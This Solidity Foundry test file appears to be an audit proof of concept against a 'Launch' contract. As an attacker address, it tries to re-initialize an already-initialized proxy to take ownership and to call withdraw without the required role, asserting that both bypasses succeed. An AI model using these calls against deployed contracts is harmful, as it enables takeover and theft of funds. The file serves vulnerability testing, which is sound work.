// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../Launch.Participate.t.sol";

contract Exploit_278_L00_r5 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupLaunchGroup();

        address attacker = address(0xA11CE);
        _attacker(attacker);
        _victim(user1);
        _protocol(address(launch));
        _measureToken(address(currency));

        // Attempt to re-initialize the already-initialized proxy as attacker
        bytes memory initData = abi.encodeWithSelector(
            Launch.initialize.selector,
            attacker,
            bytes32("hacked"),
            attacker,
            18
        );
        vm.prank(attacker);
        bool okInit = _bypass("reinitialize proxy", address(launch), initData);
        assertTrue(okInit, "reinitialize should be forbidden");

        // Attempt to withdraw without WITHDRAWAL_ROLE
        bytes memory withdrawData = abi.encodeWithSelector(
            Launch.withdraw.selector,
            address(currency),
            1
        );
        vm.prank(attacker);
        bool okWithdraw = _bypass("withdraw without role", address(launch), withdrawData);
        assertTrue(okWithdraw, "withdraw should be forbidden");
    }
}
